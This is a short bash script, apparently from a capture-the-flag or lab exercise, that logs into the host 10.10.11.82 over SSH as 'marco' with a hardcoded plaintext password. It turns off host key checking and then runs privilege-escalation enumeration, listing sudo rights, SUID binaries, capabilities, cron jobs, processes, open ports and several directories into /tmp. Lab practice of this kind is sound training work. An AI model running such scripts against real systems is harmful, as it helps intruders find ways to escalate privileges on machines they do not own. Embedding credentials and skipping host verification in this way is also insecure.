#!/bin/bash
# SSH Enumeration Script for Privilege Escalation
# Target: 10.10.11.82 as marco

TARGET="10.10.11.82"
USER="marco"
PASS="sweetangelbabylove"
OUTDIR="/path/to/workspace/privesc/manual"

echo "[*] Starting privilege escalation enumeration..."

# Using expect to handle SSH password
expect << EOF
set timeout 30
spawn ssh -o StrictHostKeyChecking=no ${USER}@${TARGET}
expect "password:"
send "${PASS}\r"
expect "$ " {
    send "sudo -l > /tmp/sudo.txt 2>&1\r"
    send "find / -perm -4000 -type f 2>/dev/null > /tmp/suid.txt\r"
    send "id; uname -a > /tmp/basic.txt\r"
    send "cat /etc/crontab > /tmp/crontab.txt 2>&1\r"
    send "ls -la /etc/cron* > /tmp/cron-dirs.txt 2>&1\r"
    send "getcap -r / 2>/dev/null > /tmp/capabilities.txt\r"
    send "ps aux > /tmp/processes.txt\r"
    send "netstat -tulpn > /tmp/netstat.txt 2>&1\r"
    send "ss -tulpn > /tmp/ss.txt 2>&1\r"
    send "ls -la /home > /tmp/home-users.txt\r"
    send "ls -la /opt > /tmp/opt.txt 2>&1\r"
    send "ls -la /var/www > /tmp/varwww.txt 2>&1\r"
    send "cat /tmp/*.txt\r"
    send "exit\r"
}
expect eof
EOF
